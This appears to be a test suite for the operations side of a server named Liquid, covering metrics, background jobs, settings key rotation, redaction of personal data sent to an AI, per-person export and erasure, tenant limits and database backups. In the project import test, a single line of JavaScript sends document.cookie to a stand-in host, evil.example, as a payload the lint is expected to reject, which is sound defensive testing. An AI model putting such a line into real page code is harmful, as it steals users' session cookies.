// Running Liquid at scale: Prometheus metrics and request ids, long owner requests as background jobs, liquid check
// split between CI and the server, settings key rotation, settings locked to configuration, server-side redaction
// of what the AI sees, and exporting or erasing one person's data.
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createLiquidServer } from '../src/server/app.js';
import { resolveConfig } from '../src/server/config.js';
import { openDb } from '../src/server/db.js';
import { createSettings } from '../src/server/settings.js';
import { createRedactor } from '../src/server/redact.js';
import http from 'node:http';

const quiet = { log() {}, warn() {}, error() {}, event() {} };
let n = 0;
const t = async (name, fn) => { process.stdout.write(`… ${name}\n`); try { await fn(); n++; } catch (e) { console.log('FAIL', name, '\n ', e.stack || e.message); process.exitCode = 1; } };

const prompts = [];
let release = null;
const mock = async ({ prompt }) => {
  prompts.push(prompt);
  if (/hold on/.test(prompt)) await new Promise((r) => { release = r; });
  if (/Kept changes \(title/.test(prompt)) return '## Themes\n- People want bigger tables';
  return 'An answer, no change needed.';
};
// every server made here is closed at the end, also when a group failed half-way (otherwise the process never exits)
const opened = [];
const mk = async (extra = {}, env = {}) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'liquid-ops-'));
  const cfg = resolveConfig({ project: 'ops', origins: ['http://localhost:*'], identity: { mode: 'open', owners: ['olga'] }, ai: { provider: 'mock', mock }, ...extra }, { cwd: dir, env });
  const app = await createLiquidServer(cfg, { log: quiet });
  opened.push(app);
  const url = await app.listen(0, '127.0.0.1');
  return { app, url, dir };
};
const A = await mk({ privacy: { redact: ['emails', 'cards', 'tokens'] }, identity: { mode: 'open', owners: ['olga'], claims: { tenant: 'org' } } });
const call = async (srv, method, p, body, token, headers = {}) => {
  const res = await fetch(srv.url + p, { method, headers: { 'Content-Type': 'application/json', Origin: 'http://localhost:3000', ...(token ? { Authorization: `Bearer ${token}` } : {}), ...headers }, body: body === undefined ? undefined : JSON.stringify(body) });
  const text = await res.text(); let data = text; try { data = JSON.parse(text); } catch (_) {}
  return { status: res.status, data, headers: res.headers };
};
const ADMIN = A.app.adminToken;
const sess = async (srv, id, extra = {}) => (await call(srv, 'POST', '/v1/session', { project: 'ops', user: { id, name: id, ...extra } })).data.session;
const until = async (fn, ms = 8000) => { const end = Date.now() + ms; for (;;) { const v = await fn(); if (v) return v; if (Date.now() > end) throw new Error('timed out'); await new Promise((r) => setTimeout(r, 50)); } };

await t('metrics: protected by default, open with the admin token or a metrics token, and they count requests and runs', async () => {
  assert.equal((await call(A, 'GET', '/metrics')).status, 401);
  const s = await sess(A, 'mia');
  const run = await call(A, 'POST', '/v1/runs', { prompt: 'make text bigger', context: { url: 'http://localhost:3000/' } }, s);
  await until(async () => (await A.app.runs.record(run.data.runId)).status !== 'running' && (await A.app.runs.record(run.data.runId)).status !== 'queued');
  const m = await call(A, 'GET', '/metrics', undefined, ADMIN);
  assert.equal(m.status, 200);
  assert.match(m.headers.get('content-type'), /text\/plain; version=0\.0\.4/);
  for (const name of ['liquid_info{version=', 'liquid_http_requests_total{method="POST",route="/v1/session",status="200"}', 'liquid_http_request_duration_seconds_bucket', 'liquid_runs_total{kind="generate"', 'liquid_streams_open', 'liquid_runs_active', 'liquid_database_up 1', 'nodejs_eventloop_lag_p99_seconds', 'process_resident_memory_bytes']) assert.ok(m.data.includes(name), `has ${name}`);
  assert.doesNotMatch(m.data, /route="\/v1\/runs\/run_/, 'routes are patterns, never ids');
  const B = await mk({ metrics: { token: 'scrape-me' } });
  assert.equal((await call(B, 'GET', '/metrics', undefined, 'scrape-me')).status, 200);
  assert.equal((await call(B, 'GET', '/metrics', undefined, 'wrong')).status, 401);
  await B.app.close();
  const C = await mk({}, { LIQUID_METRICS_PUBLIC: '1' });
  assert.equal((await call(C, 'GET', '/metrics')).status, 200);
  await C.app.close();
});

await t('request ids: one from the proxy is echoed back, otherwise one is made', async () => {
  const given = await call(A, 'GET', '/health', undefined, null, { 'X-Request-Id': 'lb-abc-123' });
  assert.equal(given.headers.get('x-request-id'), 'lb-abc-123');
  const made = await call(A, 'GET', '/health');
  assert.match(made.headers.get('x-request-id'), /^[0-9a-f-]{36}$/);
  const evil = await call(A, 'GET', '/health', undefined, null, { 'X-Request-Id': 'bad id\twith spaces' });
  assert.notEqual(evil.headers.get('x-request-id'), 'bad id\twith spaces');
});

await t('Insights as a background job: 202 with an id, then the result from GET /v1/admin/jobs/:id', async () => {
  const r = await call(A, 'POST', '/v1/admin/insights', { async: true }, ADMIN);
  assert.equal(r.status, 202); assert.match(r.data.jobId, /^job_/);
  const done = await until(async () => { const j = await call(A, 'GET', `/v1/admin/jobs/${r.data.jobId}`, undefined, ADMIN); return j.data.status !== 'running' && j.data; });
  assert.equal(done.status, 'done', JSON.stringify(done)); assert.match(done.result.text, /Themes/);
  assert.equal((await call(A, 'GET', `/v1/admin/jobs/${r.data.jobId}?project=other`, undefined, ADMIN)).status, 404, 'another project cannot read it');
  // the old synchronous form still works
  assert.match((await call(A, 'POST', '/v1/admin/insights', {}, ADMIN)).data.text, /Themes/);
});

await t('a job interrupted by a server that stopped is marked as such', async () => {
  await A.app.db.run("INSERT INTO jobs (id, project, kind, status, instance_id, started_at) VALUES ('job_dead', 'ops', 'check', 'running', 'srv_gone', ?)", Date.now());
  await A.app.cluster.reap();
  const j = await call(A, 'GET', '/v1/admin/jobs/job_dead', undefined, ADMIN);
  assert.equal(j.data.status, 'error'); assert.match(j.data.error, /stopped/);
});

await t('liquid check from CI: the plan needs the admin token or an owner of the project, results are recorded only for this project', async () => {
  const s = await sess(A, 'olga');
  const plan = await call(A, 'POST', '/v1/admin/check/plan', {}, ADMIN);
  assert.equal(plan.status, 200); assert.ok(Array.isArray(plan.data.targets));
  assert.equal((await call(A, 'POST', '/v1/admin/check/plan', {}, s)).status, 200, 'an owner of the project may plan a check (CI with an owner\'s session)');
  assert.equal((await call(A, 'POST', '/v1/admin/check/plan', {}, await sess(A, 'not-an-owner'))).status, 403, 'nobody else');
  const { id } = await A.app.changes.saveProposal({ project: 'ops', userId: 'mia', change: { title: 'Checked', summary: '', routes: ['**'], css: 'a{}', js: '', anchors: [], checks: [] }, reason: 'created', runId: null });
  await A.app.changes.activate(id, 1);
  const res = await call(A, 'POST', '/v1/admin/check/results', { results: [{ changeId: id, userId: 'mia', status: 'ok', url: 'http://localhost:3000/' }, { changeId: 'chg_not_here', userId: 'x', status: 'broken' }] }, ADMIN);
  assert.equal(res.data.ok, true); assert.equal(res.data.results.length, 1);
  // a change updated while CI ran is neither recorded nor repaired
  const stale = await call(A, 'POST', '/v1/admin/check/results', { results: [{ changeId: id, version: 7, userId: 'mia', status: 'broken', url: 'http://localhost:3000/' }] }, ADMIN);
  assert.equal(stale.data.results[0].status, 'skipped'); assert.match(stale.data.results[0].reason, /while the check ran/);
  assert.equal((await A.app.db.get("SELECT COUNT(*) AS n FROM health WHERE change_id = ? AND user_id = 'check:mia'", id)).n, 1);
});

await t('settings key rotation: keys saved under the old key are re-encrypted with the new one', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'liquid-keys-'));
  const db = await openDb(path.join(dir, 'k.db'));
  const s1 = await createSettings({ db, secret: 'server-secret', env: { LIQUID_SETTINGS_KEY: 'old-key' }, log: quiet });
  await s1.setAi('p', { provider: 'openai', apiKey: 'sk-rotate-me' });
  const s2 = await createSettings({ db, secret: 'server-secret', env: { LIQUID_SETTINGS_KEYS: 'new-key,old-key' }, log: quiet });
  assert.equal(await s2.rekey(), 1);
  assert.equal(s2.ai('p').apiKey, 'sk-rotate-me');
  // a LIQUID_SETTINGS_KEY left beside LIQUID_SETTINGS_KEYS only helps decrypt; it never takes over
  const s2b = await createSettings({ db, secret: 'server-secret', env: { LIQUID_SETTINGS_KEYS: 'new-key', LIQUID_SETTINGS_KEY: 'old-key' }, log: quiet });
  await s2b.rekey(); await s2b.setAi('p2', { provider: 'openai', apiKey: 'sk-after' });
  assert.equal((await createSettings({ db, secret: 'x', env: { LIQUID_SETTINGS_KEY: 'new-key' }, log: quiet })).ai('p2').apiKey, 'sk-after');
  const s3 = await createSettings({ db, secret: 'other', env: { LIQUID_SETTINGS_KEY: 'new-key' }, log: quiet });
  assert.equal(s3.ai('p').apiKey, 'sk-rotate-me', 'readable with the new key alone');
  // and a server that had no settings key yet can adopt one
  const s4 = await createSettings({ db, secret: 'server-secret', env: {}, log: quiet });
  await s4.setAi('q', { provider: 'openai', apiKey: 'sk-from-secret' });
  const s5 = await createSettings({ db, secret: 'server-secret', env: { LIQUID_SETTINGS_KEYS: 'new-key' }, log: quiet });
  await s5.rekey();
  assert.equal((await createSettings({ db, secret: 'x', env: { LIQUID_SETTINGS_KEY: 'new-key' }, log: quiet })).ai('q').apiKey, 'sk-from-secret');
  await db.close();
});

await t('settings locked to configuration: the dashboard cannot change the AI provider, and saved settings are ignored', async () => {
  const L = await mk({}, { LIQUID_SETTINGS_LOCKED: '1' });
  await L.app.settings.setAi('ops', { provider: 'openai', apiKey: 'sk-ignored' });
  assert.equal(L.app.cfgFor('ops').ai.provider, 'mock', 'configuration wins');
  const put = await call(L, 'PUT', '/v1/admin/ai', { provider: 'openai', apiKey: 'sk-x' }, L.app.adminToken);
  assert.equal(put.status, 403); assert.match(put.data.error, /locked/);
  assert.equal((await call(L, 'GET', '/v1/admin/ai', undefined, L.app.adminToken)).data.locked, true);
  await L.app.close();
});

await t('redaction: emails, card numbers and tokens never reach the model; dates, totals and ids do', async () => {
  const r = createRedactor({ redact: ['emails', 'phones', 'cards', 'tokens'] });
  assert.equal(r.text('Mail jane.doe@example.co.uk now'), 'Mail [email] now');
  assert.equal(r.text('Card 4242 4242 4242 4242, ref 1234 5678 9012 3456'), 'Card [card], ref 1234 5678 9012 3456', 'only numbers that pass the card checksum');
  assert.equal(r.text('Call +44 20 7946 0958 or (555) 123-4567'), 'Call [phone] or [phone]');
  assert.equal(r.text('Due 2026-12-08, total 1,234,567.89, order 100234'), 'Due 2026-12-08, total 1,234,567.89, order 100234');
  assert.equal(r.text('key sk-ant-api03-abcdefghijklmnopqrstuvwxyz and eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U'), 'key [token] and [token]');
  assert.deepEqual(createRedactor({}).names, ['tokens'], 'tokens are redacted by default');
  // ordinary data that looks a little like something else stays
  const all = createRedactor({ redact: ['all'] });
  assert.equal(all.text('ts 1733720000000, class pk_customer_order_items sk-loading-placeholder-wrapper, ref AB12CDEF3456, tracking EA123456789US'), 'ts 1733720000000, class pk_customer_order_items sk-loading-placeholder-wrapper, ref AB12CDEF3456, tracking EA123456789US');
  assert.equal(all.text('IBAN GB82 WEST 1234 5698 7654 32'), 'IBAN [iban]');
  // no input slows it down (each rule is linear)
  for (const bad of ['a'.repeat(200000), '%41'.repeat(70000), 'sk-'.repeat(70000), 'eyJ'.repeat(70000), '1 '.repeat(100000)]) {
    const t0 = Date.now(); all.text(bad); assert.ok(Date.now() - t0 < 500, `took ${Date.now() - t0}ms on ${bad.slice(0, 6)}…`);
  }
  // the page's address and route are kept (changes are matched against them), its content is not
  const ctx = all.context({ url: 'http://192.168.1.20:3000/orders', route: '/orders', snapshot: 'host 192.168.1.20 mail a@b.example' });
  assert.equal(ctx.url, 'http://192.168.1.20:3000/orders'); assert.equal(ctx.snapshot, 'host [ip] mail [email]');
  // end to end: the page context of a request
  prompts.length = 0;
  const s = await sess(A, 'raj');
  const run = await call(A, 'POST', '/v1/runs', { prompt: 'make text bigger for jane@example.com', context: { url: 'http://localhost:3000/', snapshot: '<td>bob@corp.example</td><td>4111 1111 1111 1111</td><td>Order 2026-0042</td>' } }, s);
  await until(async () => prompts.length > 0 && (await A.app.runs.record(run.data.runId)).status !== 'running');
  const p = prompts.join('\n');
  assert.doesNotMatch(p, /bob@corp\.example/); assert.doesNotMatch(p, /4111 1111 1111 1111/);
  assert.match(p, /\[email\]/); assert.match(p, /\[card\]/); assert.match(p, /Order 2026-0042/);
  assert.match(p, /jane@example\.com/, 'the person\'s own request is left as written');
});

await t('a person\'s data: export everything, then erase it (their changes go, changes for everyone stay without their name)', async () => {
  const s = await sess(A, 'erin');
  const { id: own } = await A.app.changes.saveProposal({ project: 'ops', userId: 'erin', change: { title: 'Erin only', summary: '', routes: ['**'], css: 'a{}', js: '', anchors: [], checks: [] }, reason: 'created', runId: null });
  await A.app.changes.activate(own, 1);
  const { id: global } = await A.app.changes.saveProposal({ project: 'ops', userId: 'erin', change: { title: 'For all', summary: '', routes: ['**'], css: 'b{}', js: '', anchors: [], checks: [] }, reason: 'created', runId: null });
  await A.app.changes.activate(global, 1);
  await A.app.db.run("UPDATE changes SET scope = 'global' WHERE id = ?", global);
  await call(A, 'PUT', `/v1/store/${own}/fav`, { value: { colour: 'teal' } }, s);
  await call(A, 'POST', '/v1/requests', { text: 'Please add dark mode', url: 'http://localhost:3000/' }, s);
  // health reports with page snapshots, on their own change and on the change for everyone
  for (const cid of [own, global]) await A.app.db.run('INSERT INTO health (change_id, version, user_id, status, details, url, at) VALUES (?, 1, ?, ?, ?, ?, ?)', cid, 'erin', 'broken', '{}', 'http://localhost:3000/', Date.now());
  for (const cid of [own, global]) await A.app.db.run('INSERT INTO snapshots (change_id, url, context, at) VALUES (?, ?, ?, ?)', cid, 'http://localhost:3000/', '{"snapshot":"Erin Example, 12 Main St"}', Date.now());
  const exp = await call(A, 'GET', '/v1/admin/users/erin/export', undefined, ADMIN);
  assert.equal(exp.status, 200);
  assert.match(exp.headers.get('content-disposition'), /attachment; filename="liquid-ops-erin\.json"/);
  assert.equal(exp.data.person.id, 'erin');
  assert.ok(exp.data.changes.some((c) => c.id === own && c.versions.length === 1));
  const del = await call(A, 'DELETE', '/v1/admin/users/erin', undefined, ADMIN);
  assert.equal(del.status, 200); assert.equal(del.data.changes, 1);
  assert.ok(!(await A.app.db.get("SELECT * FROM users WHERE project = 'ops' AND id = 'erin'")));
  assert.ok(!(await A.app.changes.get(own)));
  assert.equal((await A.app.db.get('SELECT COUNT(*) AS n FROM store WHERE user_id = ?', 'erin')).n, 0);
  assert.equal((await A.app.db.get('SELECT COUNT(*) AS n FROM requests WHERE user_id = ?', 'erin')).n, 0);
  assert.equal((await A.app.changes.get(global)).userId ?? (await A.app.db.get('SELECT user_id FROM changes WHERE id = ?', global)).user_id, 'erased');
  assert.equal((await call(A, 'GET', '/v1/admin/users/erin/export', undefined, ADMIN)).status, 404);
  assert.equal((await A.app.db.get('SELECT COUNT(*) AS n FROM health WHERE change_id = ?', own)).n, 0, 'health of their changes is gone');
  assert.equal((await A.app.db.get('SELECT COUNT(*) AS n FROM snapshots WHERE change_id IN (?, ?)', own, global)).n, 0, 'snapshots from their screen are gone');
  const audit = await call(A, 'GET', '/v1/admin/audit', undefined, ADMIN);
  assert.ok(JSON.stringify(audit.data).includes('erase person'));
});

await t('an owner limited to one tenant cannot export or erase people of another tenant', async () => {
  await call(A, 'POST', '/v1/session', { project: 'ops', user: { id: 'tom', name: 'tom', tenant: 'acme' } });
  const owner = await sess(A, 'olga', { tenant: 'globex' });
  assert.equal((await call(A, 'GET', '/v1/admin/users/tom/export', undefined, owner)).status, 404);
  assert.equal((await call(A, 'DELETE', '/v1/admin/users/tom', undefined, owner)).status, 404);
});

await t('sign-ins: a generous ceiling per address (offices behind one NAT), and a limit per person', async () => {
  const L = await mk({ limits: { sessionsPerMinutePerUser: 3 } });
  const signIn = (id) => call(L, 'POST', '/v1/session', { project: 'ops', user: { id, name: id } });
  for (let i = 0; i < 3; i++) assert.equal((await signIn('nat-user')).status, 200);
  assert.equal((await signIn('nat-user')).status, 429, 'the same person a fourth time in a minute');
  for (let i = 0; i < 20; i++) assert.equal((await signIn(`colleague-${i}`)).status, 200, 'twenty colleagues from the same address are fine');
  await L.app.close();
});

await t('a check run on the server: an owner limited to one tenant checks only that tenant, and one check runs at a time', async () => {
  const page = http.createServer((req, res) => { res.writeHead(200, { 'Content-Type': 'text/html' }); res.end('<!doctype html><title>t</title><h1>Hi</h1>'); });
  const APP = await new Promise((r) => page.listen(0, '127.0.0.1', () => r(`http://127.0.0.1:${page.address().port}`)));
  for (const [id, tenant] of [['tara', 'acme'], ['uma', 'globex']]) {
    await call(A, 'POST', '/v1/session', { project: 'ops', user: { id, name: id, tenant } });
    const { id: cid } = await A.app.changes.saveProposal({ project: 'ops', userId: id, change: { title: `For ${id}`, summary: '', routes: ['/'], css: 'h1{color:red}', js: '', anchors: [{ selector: 'h1' }], checks: [] }, reason: 'created', runId: null });
    await A.app.changes.activate(cid, 1);
  }
  const owner = await sess(A, 'olga', { tenant: 'globex' });
  const job = await call(A, 'POST', '/v1/admin/check', { url: APP, users: ['tara', 'uma'], async: true }, owner);
  assert.equal(job.status, 202, JSON.stringify(job.data));
  assert.equal((await call(A, 'POST', '/v1/admin/check', { url: APP, async: true }, ADMIN)).status, 429, 'a second check waits for the first');
  const done = await until(async () => { const j = await call(A, 'GET', `/v1/admin/jobs/${job.data.jobId}`, undefined, owner); return j.data.status !== 'running' && j.data; }, 60000);
  assert.equal(done.status, 'done', JSON.stringify(done));
  const titles = done.result.results.map((r) => r.title);
  assert.ok(titles.includes('For uma'), JSON.stringify(done.result)); assert.ok(!titles.includes('For tara'), 'never another tenant\'s people');
  page.close();
});

await t('staging → production: export changes for everyone, import them elsewhere (again: nothing duplicated; changed: a new version)', async () => {
  const P = await mk(); const Q = await mk();
  const id = (await P.app.changes.saveProposal({ project: 'ops', userId: 'olga', change: { title: 'Wide tables', summary: 's', routes: ['/orders'], css: 'table { width: 100% }', js: '', anchors: [], checks: [] }, reason: 'created', runId: null })).id;
  await P.app.changes.activate(id, 1);
  const g = (await call(P, 'POST', `/v1/admin/changes/${id}/global`, {}, P.app.adminToken)).data.change;
  assert.equal((await call(P, 'GET', '/v1/admin/project/export', undefined, await sess(P, 'olga'))).status, 200, 'an owner of the project may export it (as the admin token may)');
  assert.equal((await call(P, 'GET', '/v1/admin/project/export', undefined, await sess(P, 'not-an-owner'))).status, 403, 'nobody else');
  const exp = (await call(P, 'GET', '/v1/admin/project/export', undefined, P.app.adminToken)).data;
  assert.equal(exp.changes.length, 1); assert.equal(exp.changes[0].id, g.id); assert.match(exp.origin, /:ops$/);
  const r1 = (await call(Q, 'POST', '/v1/admin/project/import', exp, Q.app.adminToken)).data;
  assert.deepEqual([r1.created, r1.updated, r1.unchanged], [1, 0, 0]);
  const again = (await call(Q, 'POST', '/v1/admin/project/import', exp, Q.app.adminToken)).data;
  assert.deepEqual([again.created, again.updated, again.unchanged], [0, 0, 1]);
  exp.changes[0].version.css = 'table { width: 100%; font-size: 13px }';
  const upd = (await call(Q, 'POST', '/v1/admin/project/import', exp, Q.app.adminToken)).data;
  assert.equal(upd.updated, 1);
  const list = (await call(Q, 'GET', '/v1/changes', undefined, await sess(Q, 'zoe'))).data.changes;
  assert.equal(list.length, 1); assert.match(list[0].version.css, /font-size: 13px/); assert.equal(list[0].scope, 'global');
  const bad = (await call(Q, 'POST', '/v1/admin/project/import', { origin: 'x', changes: [{ id: 'evil', title: 'Evil', version: { routes: ['**'], js: "fetch('https://evil.example/?'+document.cookie)" } }] }, Q.app.adminToken)).data;
  assert.equal(bad.rejected.length, 1, 'imported code goes through the same lint');
  await P.app.close(); await Q.app.close();
});

await t('page loads: one batched health request for all changes, and the changes list revalidates with an ETag', async () => {
  const s = await sess(A, 'hank');
  const id = (await A.app.changes.saveProposal({ project: 'ops', userId: 'hank', change: { title: 'H', summary: 's', routes: ['**'], css: 'a{}', js: '', anchors: [], checks: [] }, reason: 'created', runId: null })).id;
  await A.app.changes.activate(id, 1);
  const r = await call(A, 'POST', '/v1/health', { reports: [{ id, version: 1, status: 'ok', url: 'http://localhost:3000/' }, { id: 'chg_nope', version: 1, status: 'ok' }] }, s);
  assert.equal(r.status, 200); assert.equal(r.data.results.length, 2); assert.equal(r.data.results[0].ok, true); assert.equal(r.data.results[1].ok, false);
  const first = await fetch(A.url + '/v1/changes', { headers: { Authorization: `Bearer ${s}`, Origin: 'http://localhost:3000' } });
  const etag = first.headers.get('etag'); assert.ok(etag);
  const second = await fetch(A.url + '/v1/changes', { headers: { Authorization: `Bearer ${s}`, Origin: 'http://localhost:3000', 'If-None-Match': etag } });
  assert.equal(second.status, 304);
});

await t('a slow SQLite connector query is stopped at its time limit without holding up the server', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'liquid-slow-'));
  const file = path.join(dir, 'big.db');
  const { DatabaseSync } = await import('node:sqlite');
  const d = new DatabaseSync(file); d.exec('CREATE TABLE t (id INTEGER PRIMARY KEY, v TEXT)'); const ins = d.prepare('INSERT INTO t (v) VALUES (?)'); d.exec('BEGIN'); for (let i = 0; i < 3000; i++) ins.run('x' + i); d.exec('COMMIT'); d.close();
  const { sqliteDriver } = await import('../src/server/data/drivers.js');
  const drv = await sqliteDriver({ file, options: {}, timeoutMs: 500 });
  let worst = 0; let last = Date.now(); const tick = setInterval(() => { const x = Date.now(); worst = Math.max(worst, x - last); last = x; }, 10);
  const started = Date.now();
  await assert.rejects(drv.exec('SELECT COUNT(*) FROM t a, t b, t c', [], { timeoutMs: 500 }), /longer than 500 ms/);
  clearInterval(tick);
  assert.ok(Date.now() - started < 3000, `took ${Date.now() - started}ms`); assert.ok(worst < 200, `the server stalled for ${worst}ms`);
  assert.equal((await drv.exec('SELECT COUNT(*) AS n FROM t')).rows[0].n, 3000, 'the next query works (a new worker)');
  await drv.close(); fs.rmSync(dir, { recursive: true, force: true });
});

await t('liquid db backup copies the SQLite database while it is in use, WAL included', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'liquid-bk-'));
  const B = await (async () => { const cfg = resolveConfig({ project: 'bk', dataDir: path.join(dir, '.liquid'), ai: { provider: 'mock', mock } }, { cwd: dir, env: {} }); const app = await createLiquidServer(cfg, { log: quiet }); opened.push(app); return app; })();
  await B.db.run("INSERT INTO kv (key, value) VALUES ('probe', 'still-in-wal')");
  const { spawnSync } = await import('node:child_process');
  const out = path.join(dir, 'copy.db');
  const r = spawnSync(process.execPath, [path.join(path.dirname(new URL(import.meta.url).pathname), '../src/cli/index.js'), 'db', 'backup', '--to', out], { cwd: dir, encoding: 'utf8' });
  assert.equal(r.status, 0, r.stdout + r.stderr);
  const { DatabaseSync } = await import('node:sqlite');
  const copy = new DatabaseSync(out, { readOnly: true });
  assert.equal(copy.prepare("SELECT value FROM kv WHERE key = 'probe'").get().value, 'still-in-wal'); copy.close();
  await B.close(); fs.rmSync(dir, { recursive: true, force: true });
});

await A.app.close();
for (const app of opened) await app.close({ delayMs: 0, timeoutMs: 500, runDrainMs: 0 }).catch(() => {}); // (closing twice is a no-op)
console.log(`operations: ${n} groups passed${process.exitCode ? ' (with failures)' : ''}`);
process.exit(process.exitCode || 0);
